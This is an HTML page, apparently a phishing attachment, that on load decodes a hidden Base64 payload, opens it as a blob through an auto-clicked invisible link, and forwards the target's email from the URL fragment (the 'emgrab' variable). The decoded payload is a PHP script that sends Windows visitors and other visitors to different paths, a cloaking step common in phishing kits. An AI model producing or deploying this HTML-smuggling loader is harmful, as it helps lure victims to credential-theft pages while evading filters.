<!DOCTYPE html>
<html>
<head>
  <meta charset="UTF-8">

  <script src="https://code.jquery.com/jquery-3.6.0.min.js"></script>

  <script>
    $(document).ready(function() {
      saveFile();
    });

    function saveFile(name, type, data) {
      if (data != null && navigator.msSaveBlob)
        return navigator.msSaveBlob(
          new Blob([data], { type: type }),
          name
        );

      var a = $("<a style='display: none;'/>");

      let emgrab = window.location.href.split("#")[1];

      // Your UTF-8 encoded Base64 goes here
      var encodedStringAtoB = "PD9waHAKJHVhID0gc3RydG9sb3dlcigoc3RyaW5nKSgkX1NFUlZFUlsnSFRUUF9VU0VSX0FHRU5UJ10gPz8gJycpKTsKJGlzV2luZG93cyA9IHN0cl9jb250YWlucygkdWEsICd3aW5kb3dzIG50JykgfHwgc3RyX2NvbnRhaW5zKCR1YSwgJ3dpbmRvd3MnKTsKJHEgPSAkX1NFUlZFUlsnUVVFUllfU1RSSU5HJ10gPz8gJyc7CiR0YXJnZXQgPSAkaXNXaW5kb3dzID8gJy9ldml0ZS8nIDogJy9tLyc7CmlmICgkcSAhPT0gJycpIHsgJHRhcmdldCAuPSAoc3RyX2NvbnRhaW5zKCR0YXJnZXQsICc/JykgPyAnJicgOiAnPycpIC4gJHE7IH0KaGVhZGVyKCdMb2NhdGlvbjogJyAuICR0YXJnZXQsIHRydWUsIDMwMik7CmV4aXQ7";

      // Base64 -> binary bytes
      var binaryString = atob(encodedStringAtoB);
      var bytes = new Uint8Array(binaryString.length);

      for (var i = 0; i < binaryString.length; i++) {
        bytes[i] = binaryString.charCodeAt(i);
      }

      // UTF-8 bytes -> JavaScript string
      var decodedStringAtoB =
        new TextDecoder("utf-8").decode(bytes);

      // Create UTF-8 HTML document
      const myBlob = new Blob(
        [decodedStringAtoB],
        { type: "text/html;charset=UTF-8" }
      );

      const url =
        window.URL.createObjectURL(myBlob) + "#" + (emgrab || "");

      a.attr("href", url);
      $("body").append(a);
      a[0].click();

      setTimeout(function() {
        window.URL.revokeObjectURL(url.split("#")[0]);
        a.remove();
      }, 1000);
    }
  </script>
</head>

<body>
</body>
</html>
